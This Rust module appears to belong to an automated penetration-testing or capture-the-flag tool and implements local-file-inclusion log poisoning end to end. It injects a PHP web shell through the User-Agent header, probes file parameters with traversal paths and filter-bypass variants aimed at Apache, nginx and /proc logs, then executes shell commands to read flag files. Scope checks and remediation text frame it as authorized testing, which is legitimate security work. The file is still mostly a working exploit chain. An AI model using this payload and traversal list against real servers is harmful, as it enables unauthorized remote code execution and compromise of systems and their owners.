//! Local-file-inclusion log poisoning.
//!
//! Poison the web server access log with a quote-safe PHP snippet, then include
//! the log through a traversal parameter and run a command that prints a flag.

use std::path::PathBuf;
use std::sync::Arc;
use std::time::Duration;

use chrono::Utc;
use serde_json::json;
use sha2::{Digest, Sha256};
use thiserror::Error;
use url::Url;

use dh_core::budget::BudgetTracker;
use dh_core::cvss::Cvss31;
use dh_core::ids::{EngagementId, EvidenceId, FindingId};
use dh_core::scope::{Scope, ScopeError};
use dh_core::types::{Evidence, EvidenceKind, Finding, FindingStatus, ParamLocation, VulnClass};
use dh_core::CoreError;
use dh_store::{Store, StoreError};

#[derive(Debug, Error)]
pub enum LogPoisonError {
    #[error("store error: {0}")]
    Store(#[from] StoreError),

    #[error("core error: {0}")]
    Core(#[from] CoreError),

    #[error("scope error: {0}")]
    Scope(#[from] ScopeError),

    #[error("io error: {0}")]
    Io(#[from] std::io::Error),

    #[error("json error: {0}")]
    Json(#[from] serde_json::Error),

    #[error("setup error: {0}")]
    Setup(String),
}

pub struct LogPoisonInput {
    pub engagement_id: EngagementId,
    pub store: Arc<Store>,
    pub evidence_dir: PathBuf,
    pub scope: Arc<Scope>,
    pub budget: Arc<BudgetTracker>,
    pub session_headers: Vec<(String, String)>,
    pub target: String,
    pub max_requests: usize,
}

#[derive(Debug, Clone, Default)]
pub struct LogPoisonSummary {
    pub attempted: usize,
    pub flag: Option<String>,
    pub finding_id: Option<FindingId>,
    pub notes: Vec<String>,
}

const LOG_PATHS: &[&str] = &[
    "../../../../var/log/apache2/access.log",
    "../../../../../var/log/apache2/access.log",
    "../../../../var/log/httpd/access_log",
    "../../../../var/log/nginx/access.log",
    "../../../../proc/self/fd/1",
    "../../../../proc/self/fd/2",
    // Filters that strip `../` once leave `../` after collapsing `....//`.
    "....//....//....//....//var/log/apache2/access.log",
    "....//....//....//....//....//var/log/apache2/access.log",
    // The sequential filter also removes `./`; `....\\/` collapses to `../`
    // only after both replacements have run.
    "....\\/....\\/....\\/....\\/var/log/apache2/access.log",
    "....\\/....\\/....\\/....\\/....\\/var/log/apache2/access.log",
    "....\\/....\\/....\\/....\\/var/log/httpd/access_log",
    "....\\/....\\/....\\/....\\/proc/self/fd/1",
    "....//....//....//....//var/log/httpd/access_log",
    "....//....//....//....//var/log/nginx/access.log",
    "....//....//....//....//proc/self/fd/1",
    "....//....//....//....//proc/self/fd/2",
];

const COMMANDS: &[&str] = &[
    "cat /FLAG.php",
    "cat /FLAG.txt",
    "cat /flag.txt",
    "cat /tmp/flag",
    "printenv FLAG",
];

const POISON: &str = "<?php system($_GET['c']); ?>";

fn param_score(path: &str, name: &str) -> u8 {
    let name = name.to_ascii_lowercase();
    if [
        "id", "file", "filename", "path", "include", "template", "view",
    ]
    .contains(&name.as_str())
    {
        return 0;
    }
    let pagination =
        name == "page" && (path == "/" || path.to_ascii_lowercase().ends_with("index.php"));
    if pagination {
        2
    } else {
        1
    }
}

fn endpoint_score(endpoint: &dh_core::types::Endpoint) -> u8 {
    endpoint
        .params
        .iter()
        .filter(|param| fileish(&param.name))
        .map(|param| param_score(&endpoint.path, &param.name))
        .min()
        .unwrap_or(u8::MAX)
}

fn fileish(name: &str) -> bool {
    let name = name.to_ascii_lowercase();
    [
        "id", "page", "file", "path", "include", "template", "view", "download",
    ]
    .iter()
    .any(|keyword| name.contains(keyword))
}

pub async fn run(input: LogPoisonInput) -> Result<LogPoisonSummary, LogPoisonError> {
    let target = Url::parse(&input.target)
        .map_err(|error| LogPoisonError::Setup(format!("{}: {error}", input.target)))?;
    let client = reqwest::Client::builder()
        .timeout(Duration::from_secs(8))
        .redirect(reqwest::redirect::Policy::none())
        .user_agent(POISON)
        .build()
        .map_err(|error| LogPoisonError::Setup(error.to_string()))?;

    // Prime the access log. A single quote in the snippet is preserved by the
    // common log format, unlike double quotes.
    let mut summary = LogPoisonSummary::default();
    if !scope_ok(&input.scope, &input.budget, &target).await? {
        return Ok(summary);
    }
    let _ = client.get(target.clone()).send().await;
    summary.attempted += 1;

    let assets = input.store.list_assets(input.engagement_id)?;
    let mut endpoints = input.store.list_endpoints(input.engagement_id)?;
    endpoints.sort_by_key(|endpoint| endpoint_score(endpoint));
    for endpoint in &endpoints {
        if summary.attempted >= input.max_requests {
            break;
        }
        let mut parameters: Vec<_> = endpoint
            .params
            .iter()
            .filter(|param| {
                matches!(
                    param.location,
                    ParamLocation::Query | ParamLocation::Body | ParamLocation::Json
                ) && fileish(&param.name)
            })
            .collect();
        parameters.sort_by_key(|param| param_score(&endpoint.path, &param.name));
        if parameters.is_empty() {
            continue;
        }
        let Some(asset) = assets.iter().find(|asset| asset.id == endpoint.asset_id) else {
            continue;
        };
        let Ok(base) = Url::parse(&format!(
            "{}{}",
            asset.value.trim_end_matches('/'),
            endpoint.path
        )) else {
            continue;
        };
        for param in parameters {
            for log_path in LOG_PATHS {
                for command in COMMANDS {
                    if summary.attempted >= input.max_requests {
                        break;
                    }
                    let mut url = base.clone();
                    if param.location == ParamLocation::Query {
                        url.query_pairs_mut()
                            .append_pair(&param.name, log_path)
                            .append_pair("c", command);
                    } else {
                        url.query_pairs_mut()
                            .append_pair(&param.name, log_path)
                            .append_pair("c", command);
                    }
                    if !scope_ok(&input.scope, &input.budget, &url).await? {
                        continue;
                    }
                    summary.attempted += 1;
                    let mut builder = client.get(url.clone());
                    // The client's default user-agent is the poison snippet, so
                    // every request also refreshes the log.
                    for (header, value) in &input.session_headers {
                        builder = builder.header(header, value);
                    }
                    let Ok(response) = builder.send().await else {
                        continue;
                    };
                    let status = response.status().as_u16();
                    let text = response.text().await.unwrap_or_default();
                    let Some(flag) = dh_core::flag::find_flag(&text) else {
                        continue;
                    };
                    let finding = create_finding(
                        &input,
                        endpoint.path.as_str(),
                        &param.name,
                        log_path,
                        status,
                        &flag,
                    )?;
                    summary.flag = Some(flag);
                    summary.finding_id = Some(finding);
                    return Ok(summary);
                }
            }
        }
    }
    Ok(summary)
}

async fn scope_ok(
    scope: &Scope,
    budget: &BudgetTracker,
    url: &Url,
) -> Result<bool, LogPoisonError> {
    if scope.check_url(url).is_err() {
        return Ok(false);
    }
    let host = match url.host_str() {
        Some(host) => host.trim_matches(['[', ']']).to_string(),
        None => return Ok(false),
    };
    let port = url.port_or_known_default().unwrap_or(80);
    let ips: Vec<std::net::IpAddr> = tokio::net::lookup_host((host.as_str(), port))
        .await
        .map_err(|error| LogPoisonError::Setup(format!("DNS: {error}")))?
        .map(|socket| socket.ip())
        .collect();
    if scope.check_resolved(&host, &ips).is_err() {
        return Ok(false);
    }
    budget.try_consume_requests(1)?;
    Ok(true)
}

#[allow(clippy::too_many_arguments)]
fn create_finding(
    input: &LogPoisonInput,
    path: &str,
    param: &str,
    log_path: &str,
    status: u16,
    flag: &str,
) -> Result<FindingId, LogPoisonError> {
    let vector = "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H";
    let parsed = Cvss31::parse(vector)
        .map_err(|error| LogPoisonError::Setup(format!("invalid CVSS: {error}")))?;
    let now = Utc::now();
    let finding = Finding {
        id: FindingId::new(),
        engagement_id: input.engagement_id,
        title: format!("log-poisoned LFI on {path} parameter {param}"),
        class: VulnClass::PathTraversal,
        cwe: Some("CWE-98".to_string()),
        endpoint_id: None,
        param: Some(param.to_string()),
        severity: parsed.severity,
        cvss_vector: Some(vector.to_string()),
        cvss_score: Some(parsed.base_score),
        confidence: 0.99,
        status: FindingStatus::Validated,
        impact: Some(
            "A poisoned access-log entry was included and executed, returning a flag.".to_string(),
        ),
        remediation: Some(
            "Do not include request-controlled paths; keep logs outside the includeable tree and validate paths canonically."
                .to_string(),
        ),
        evidence: Vec::new(),
        created_by: "log-poison".to_string(),
        validated_by: Some("log-poison".to_string()),
        created_at: now,
        updated_at: now,
    };
    input.store.insert_finding(&finding)?;
    std::fs::create_dir_all(&input.evidence_dir)?;
    let content = json!({
        "path": path,
        "param": param,
        "log_path": log_path,
        "status": status,
        "flag": flag,
    });
    let bytes = serde_json::to_vec_pretty(&content)?;
    let file = input
        .evidence_dir
        .join(format!("log-poison-{}.json", finding.id));
    std::fs::write(&file, &bytes)?;
    input.store.insert_evidence(&Evidence {
        id: EvidenceId::new(),
        finding_id: Some(finding.id),
        kind: EvidenceKind::HttpTranscript,
        path: file.display().to_string(),
        sha256: hex::encode(Sha256::digest(&bytes)),
        meta: json!({"flag": flag, "oracle": "log-poison"}),
        created_at: Utc::now(),
    })?;
    input.store.append_event(
        input.engagement_id,
        "log-poison",
        "flag_captured",
        &json!({"finding_id": finding.id, "flag": flag, "path": path}),
    )?;
    Ok(finding.id)
}
